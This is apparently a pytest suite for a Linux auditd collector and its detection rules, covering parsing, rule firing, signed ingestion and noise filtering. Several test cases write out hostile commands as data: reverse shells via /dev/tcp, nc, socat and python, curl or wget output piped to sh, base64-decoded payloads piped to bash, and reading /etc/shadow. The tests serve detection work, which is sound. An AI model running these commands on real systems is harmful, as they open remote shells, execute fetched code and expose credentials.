"""H3.1 Linux auditd: collector parsing on a real audit log, text operators, process rules."""
import importlib.util
from pathlib import Path

import pytest

from backend.detections import engine
from backend.detections.rules import (AUDIT_CONFIG_CHANGED, IAM_IDENTITY_FILE_CHANGED, PROC_DOWNLOAD_EXECUTE,
                                      PROC_ENCODED_PAYLOAD, PROC_EXEC_FROM_TEMP, PROC_REVERSE_SHELL, RULES,
                                      DetectionRule, _validate_rule)

_ROOT = Path(__file__).resolve().parents[1]
_SPEC = importlib.util.spec_from_file_location("auditd_collector", _ROOT / "tools" / "collector" / "auditd_collector.py")
collector = importlib.util.module_from_spec(_SPEC)
_SPEC.loader.exec_module(collector)

# Captured from a real auditd 3.x (no EOE records) while running attack-like commands as a lab user.
SAMPLE = _ROOT / "tests" / "fixtures" / "auditd_sample.txt"
PROCESS_RULES = (PROC_REVERSE_SHELL, PROC_DOWNLOAD_EXECUTE, PROC_EXEC_FROM_TEMP, PROC_ENCODED_PAYLOAD,
                 IAM_IDENTITY_FILE_CHANGED, AUDIT_CONFIG_CHANGED)


class _FixedAccounts:
    """The sample log was captured on a machine with a lab user (uid 1001); do not depend on this machine's accounts."""
    _NAMES = {0: "root", 1001: "labuser"}

    @classmethod
    def getpwuid(cls, uid):
        if uid not in cls._NAMES:
            raise KeyError(uid)
        return type("pw", (), {"pw_name": cls._NAMES[uid]})


@pytest.fixture(autouse=True)
def _fixed_accounts(monkeypatch):
    monkeypatch.setattr(collector, "pwd", _FixedAccounts)


def _events(lines):
    assembler, processes, events = collector.Assembler(), collector.Processes(live=False), []
    for line in lines:
        for records in assembler.feed(line):
            event = collector.build_event(records, "lab-vm", processes)
            if event:
                events.append(event)
    for records in assembler.flush():
        event = collector.build_event(records, "lab-vm", processes)
        if event:
            events.append(event)
    return events


def _context(event):
    payload = dict(event["source_payload"])
    fields = payload.pop("source_fields", {})
    return {"payload": {**payload, "extensions": {"source_fields": fields}}}


def _fired(event):
    return {rule.rule_id for rule in RULES if engine.evaluate(rule, _context(event))[0]}


@pytest.fixture
def sample_events():
    return _events(SAMPLE.read_text().splitlines())


def test_parse_fields_handles_nested_msg_and_enriched_names():
    body = ("pid=10 uid=0 auid=1001 msg='op=add_rule key=\"x y\" res=1'\x1dAUID=\"labuser\" UID=\"root\"")
    fields = collector.parse_fields(body)
    assert fields["pid"] == "10" and fields["auid"] == "1001"
    assert fields["op"] == "add_rule" and fields["key"] == "x y" and fields["res"] == "1"
    assert fields["_AUID"] == "labuser" and fields["_UID"] == "root"


def test_unhex_decodes_hex_arguments_and_keeps_plain_text():
    assert collector.unhex("2F746D702F612062") == "/tmp/a b"
    assert collector.unhex("ls") == "ls"


def test_real_log_produces_expected_events(sample_events):
    activities = [e["source_payload"]["activity"] for e in sample_events]
    assert "process_started" in activities
    assert "identity_file_changed" in activities
    assert "audit_config_changed" in activities
    keys = [e["idempotency_key"] for e in sample_events]
    assert len(keys) == len(set(keys)), "one audit event must yield at most one submission"
    for event in sample_events:
        assert event["event_time"].endswith("Z") and event["source_payload"]["summary"]


def test_failed_path_lookups_are_not_reported(sample_events):
    # execve tries each PATH entry; ENOENT attempts must not appear as separate process starts
    commands = [e["source_payload"]["source_fields"].get("process.command_line") for e in sample_events
                if e["source_payload"]["activity"] == "process_started"]
    assert all(commands.count(c) == 1 for c in commands if c and "hidden_tool" in c)


def test_process_event_carries_analyst_fields(sample_events):
    hidden = [e for e in sample_events if e["source_payload"]["source_fields"].get("process.executable") == "/tmp/.hidden_tool"]
    assert len(hidden) == 1
    fields = hidden[0]["source_payload"]["source_fields"]
    assert fields["user.name"] == "labuser" and fields["host.name"] == "lab-vm"
    assert fields["process.parent.name"] == "bash"
    assert fields["process.working_directory"] and fields["process.pid"] > 0
    assert "--beacon" in fields["process.command_line"]


def test_real_attacks_fire_the_process_rules(sample_events):
    fired = set()
    for event in sample_events:
        fired |= _fired(event)
    # the sample's base64 output went to /dev/null, not a shell, so the encoded-payload rule must stay quiet
    assert PROC_ENCODED_PAYLOAD.rule_id not in fired
    for rule in [r for r in PROCESS_RULES if r is not PROC_ENCODED_PAYLOAD]:
        assert rule.rule_id in fired, f"{rule.rule_id} did not fire on the captured attack log"


def test_temp_folder_rule_fires_on_the_dropped_tool_only(sample_events):
    temp = [e for e in sample_events if PROC_EXEC_FROM_TEMP.rule_id in _fired(e)]
    assert [e["source_payload"]["source_fields"]["process.executable"] for e in temp] == ["/tmp/.hidden_tool"]


def _process(command, executable="/usr/bin/bash"):
    return {"source_payload": {"category": "process", "activity": "process_started", "summary": "x",
                               "source_fields": {"process.command_line": command, "process.executable": executable}}}


@pytest.mark.parametrize("command,rule", [
    ("bash -i >& /dev/tcp/10.0.0.5/4444 0>&1", PROC_REVERSE_SHELL),
    ("nc -e /bin/sh 10.0.0.5 4444", PROC_REVERSE_SHELL),
    ("socat tcp:10.0.0.5:4444 exec:/bin/bash", PROC_REVERSE_SHELL),
    ("python3 -c import socket,os,pty;s=socket.socket();os.dup2(s.fileno(),0)", PROC_REVERSE_SHELL),
    ("curl -fsSL http://x.example/i.sh | sh", PROC_DOWNLOAD_EXECUTE),
    ("wget -qO- http://x.example/i | sudo bash", PROC_DOWNLOAD_EXECUTE),
    ("curl -o /tmp/a http://x.example/a && chmod +x /tmp/a", PROC_DOWNLOAD_EXECUTE),
    ("echo aWQK | base64 -d | bash", PROC_ENCODED_PAYLOAD),
    ("base64 --decode p.b64 | python3", PROC_ENCODED_PAYLOAD),
])
def test_attack_commands_fire(command, rule):
    assert rule.rule_id in _fired(_process(command))


@pytest.mark.parametrize("command", [
    "ls -la /tmp", "curl -s https://example.com/status", "base64 -d data.b64 > out.bin",
    "cat /dev/tcp_notes.txt", "git log --oneline | less", "bash ./deploy.sh",
])
def test_benign_commands_do_not_fire(command):
    process_rules = {r.rule_id for r in PROCESS_RULES}
    assert not (_fired(_process(command)) & process_rules)


def test_text_operators():
    ctx = {"payload": {"extensions": {"source_fields": {"process.command_line": "Bash -c ID"}}}}
    clause = lambda op, value: engine._compare({"op": op, "value": value},
                                               engine.resolve_field(ctx, "fields.process.command_line"))
    assert clause("contains", "-C id") and clause("startswith", ["zsh", "bash"])
    assert clause("matches", r"^bash\s") and not clause("matches", r"^zsh\s")  # case-insensitive
    assert not engine._compare({"op": "contains", "value": "x"}, 42)
    assert engine.resolve_field({"payload": {}}, "fields.process.name") is None


def test_text_matching_is_bounded():
    long_text = "a" * 10000 + "/dev/tcp/1.2.3.4/80"
    assert not engine._compare({"op": "contains", "value": "/dev/tcp"}, long_text)


def _rule(clause):
    return DetectionRule(rule_id="drl_test_text_ops", version=1, enabled=True, alert_severity="low",
                         title="t", description="d", rationale="r", condition={"all": [clause]})


@pytest.mark.parametrize("clause", [
    {"field": "fields.process.command_line", "op": "matches", "value": "("},
    {"field": "fields.process.command_line", "op": "matches", "value": "a" * 201},
    {"field": "fields.process.command_line", "op": "contains", "value": []},
    {"field": "fields.process.command_line", "op": "contains", "value": [""]},
    {"field": "fields.process.command_line", "op": "startswith", "value": 5},
])
def test_invalid_text_clauses_are_rejected(clause):
    with pytest.raises(ValueError):
        _validate_rule(_rule(clause))


def test_every_process_rule_has_mitre_mapping():
    for rule in PROCESS_RULES:
        assert rule.mitre and all(t.startswith("T") for t in rule.mitre)


# --- through the API: signed ingestion -> detection -> Key facts ---------------------------------
def test_auditd_events_raise_alerts_and_key_facts(api_env, tmp_path):
    import json
    import secrets
    import time
    import uuid
    from datetime import datetime, timezone

    from cryptography.hazmat.primitives.serialization import load_pem_private_key
    from test_api_security import auth
    from test_behavior_detection import _alerts
    from test_behavior_detection import collector as ssh_collector

    from backend.events.workloads import issue_workload_key

    client, token, _ = api_env
    key_file = tmp_path / "auditd.pem"
    credential = issue_workload_key(tenant_id="tenant_default", source_id="linux-auditd",
                                    source_instance_id="lab-vm", connector_id="auditd", product="auditd",
                                    private_key_file=key_file, expires_in_days=1)
    key = load_pem_private_key(key_file.read_bytes(), password=None)
    path = "/api/v1/tenants/tenant_default/events"
    now = datetime.now(timezone.utc).isoformat(timespec="milliseconds").replace("+00:00", "Z")
    matched = {}
    for event in _events(SAMPLE.read_text().splitlines()):
        event = {**event, "event_time": now, "idempotency_key": event["idempotency_key"] + uuid.uuid4().hex[:6]}
        raw = json.dumps(event, sort_keys=True, separators=(",", ":")).encode()
        timestamp, nonce = str(int(time.time())), secrets.token_hex(16)
        signature = key.sign(ssh_collector.signing_message(path, timestamp, nonce, raw)).hex()
        response = client.post(path, content=raw, headers={
            "Content-Type": "application/json", "X-Sentinel-Key-Id": credential["key_id"],
            "X-Sentinel-Timestamp": timestamp, "X-Sentinel-Nonce": nonce, "X-Sentinel-Signature": signature})
        assert response.status_code == 202, response.text
        for rule_id in response.json()["detection"]["matched_rule_ids"]:
            matched.setdefault(rule_id, response.json()["event_id"])
    for rule in [r for r in PROCESS_RULES if r is not PROC_ENCODED_PAYLOAD]:
        assert rule.rule_id in matched, rule.rule_id

    alert = _alerts(client, token, PROC_EXEC_FROM_TEMP.rule_id)[0]
    facts = client.get(f"/api/v1/tenants/tenant_default/context/alerts/{alert['alert_id']}",
                       headers=auth(token("subject-a")))
    assert facts.status_code == 200, facts.text
    program = facts.json()["process"]
    assert program["executable"] == "/tmp/.hidden_tool" and program["from_temp_folder"] is True
    assert program["parent"]["name"] == "bash" and program["user"] == "labuser"

    rules = client.get("/api/v1/tenants/tenant_default/detection-tuning/rules", headers=auth(token("subject-a")))
    assert rules.status_code == 200, rules.text
    by_id = {r["rule_id"]: r for r in rules.json()["rules"]}
    assert by_id[PROC_REVERSE_SHELL.rule_id]["mitre"] == ["T1059.004"]


def test_audit_config_file_write_is_reported():
    lines = [
        'type=SYSCALL msg=audit(1797385900.100:900): arch=c000003e syscall=257 success=yes exit=3 a0=ffffff9c '
        'ppid=1 pid=2001 auid=1001 uid=0 gid=0 euid=0 comm="vi" exe="/usr/bin/vim.basic" key="sentinel_audit_config"'
        '\x1dARCH=x86_64 SYSCALL=openat AUID="labuser" UID="root"',
        'type=PATH msg=audit(1797385900.100:900): item=1 name="/etc/audit/rules.d/50-sentinel.rules" inode=5 nametype=NORMAL',
    ]
    events = _events(lines)
    assert len(events) == 1
    payload = events[0]["source_payload"]
    assert payload["activity"] == "audit_config_changed"
    assert payload["source_fields"]["file.path"] == "/etc/audit/rules.d/50-sentinel.rules"
    assert AUDIT_CONFIG_CHANGED.rule_id in _fired(events[0])


def test_interleaved_pipeline_records_are_joined_per_event():
    # real auditd output for `echo x | base64 -d | sh`: two execs written interleaved
    head = "type={} msg=audit(1797386253.374:{}): "
    lines = [
        head.format("SYSCALL", 194) + 'arch=c000003e syscall=59 success=yes exit=0 ppid=10 pid=11 auid=1001 uid=1001 euid=1001 comm="base64" exe="/usr/bin/base64" key="sentinel_exec"',
        head.format("SYSCALL", 195) + 'arch=c000003e syscall=59 success=yes exit=0 ppid=10 pid=12 auid=1001 uid=1001 euid=1001 comm="sh" exe="/usr/bin/dash" key="sentinel_exec"',
        head.format("EXECVE", 195) + 'argc=1 a0="sh"',
        head.format("EXECVE", 194) + 'argc=2 a0="base64" a1="-d"',
        head.format("CWD", 195) + 'cwd="/home/labuser"',
        head.format("CWD", 194) + 'cwd="/home/labuser"',
        head.format("PATH", 195) + 'item=0 name="/usr/bin/sh"',
        head.format("PATH", 194) + 'item=0 name="/usr/bin/base64"',
        head.format("PROCTITLE", 195) + 'proctitle="sh"',
        head.format("PROCTITLE", 194) + 'proctitle=626173653634002D64',
    ]
    commands = sorted(e["source_payload"]["source_fields"]["process.command_line"] for e in _events(lines))
    assert commands == ["base64 -d", "sh"]


# --- known developer-tool polling (seen on the VM: VS Code remote terminal host) ------------------
_VS = "/home/ubuntu/.vscode-server/bin/c1c08d4bc39acf595a956a93846b9cd257d466af/out/vs/base/node/cpuUsage.sh"


def _exec_lines(serial, pid, ppid, args, comm, exe):
    head = f"type={{}} msg=audit(1797387618.{serial:03d}:{serial}): "
    hexed = lambda a: a.encode().hex().upper() if (" " in a or '"' in a) else f'"{a}"'
    return [
        head.format("SYSCALL") + f'arch=c000003e syscall=59 success=yes exit=0 ppid={ppid} pid={pid} auid=1000 '
        f'uid=1000 euid=1000 tty=(none) ses=3 comm="{comm}" exe="{exe}" key="sentinel_exec"',
        head.format("EXECVE") + f"argc={len(args)} " + " ".join(f"a{i}={hexed(a)}" for i, a in enumerate(args)),
        head.format("CWD") + 'cwd="/home/ubuntu"',
        head.format("PROCTITLE") + "proctitle=" + "\x00".join(args).encode().hex().upper(),
    ]


def test_vscode_cpu_polling_is_dropped():
    lines = (_exec_lines(1, 101, 50, ["/bin/sh", "-c", f'"{_VS}" 473834'], "sh", "/usr/bin/dash")
             + _exec_lines(2, 102, 101, ["/bin/bash", _VS, "473834"], "cpuUsage.sh", "/usr/bin/bash")
             + _exec_lines(3, 103, 102, ["cat", "/proc/473834/stat"], "cat", "/usr/bin/cat"))
    assert _events(lines) == []


@pytest.mark.parametrize("args", [
    ["cat", "/etc/shadow"],                     # other cat by the same parent: reported
    ["cat", "/proc/473834/stat", "/etc/shadow"],  # extra argument: reported
])
def test_lookalikes_under_the_poller_are_still_reported(args):
    lines = (_exec_lines(2, 102, 101, ["/bin/bash", _VS, "473834"], "cpuUsage.sh", "/usr/bin/bash")
             + _exec_lines(3, 103, 102, args, "cat", "/usr/bin/cat"))
    assert [e["source_payload"]["source_fields"]["process.command_line"] for e in _events(lines)] == [" ".join(args)]


def test_proc_stat_read_from_another_parent_is_reported():
    lines = (_exec_lines(2, 102, 101, ["/bin/bash", "/tmp/x.sh"], "bash", "/usr/bin/bash")
             + _exec_lines(3, 103, 102, ["cat", "/proc/1/stat"], "cat", "/usr/bin/cat"))
    assert len(_events(lines)) == 2


def test_fake_vscode_path_in_tmp_is_reported():
    fake = "/tmp/.vscode-server/bin/notahash/out/vs/base/node/cpuUsage.sh"
    assert len(_events(_exec_lines(1, 101, 50, ["/bin/bash", fake, "1"], "bash", "/usr/bin/bash"))) == 1


def test_quoted_numeric_arguments_are_not_hex_decoded():
    # auditd writes a2="473834" (plain text, quoted); only unquoted values are hex
    lines = _exec_lines(5, 105, 50, ["kill", "-9", "473834"], "kill", "/usr/bin/kill")
    assert _events(lines)[0]["source_payload"]["source_fields"]["process.command_line"] == "kill -9 473834"
    lines = _exec_lines(6, 106, 50, ["echo", "a b"], "echo", "/usr/bin/echo")  # a1 is hex: 612062
    assert _events(lines)[0]["source_payload"]["source_fields"]["process.command_line"] == "echo 'a b'"
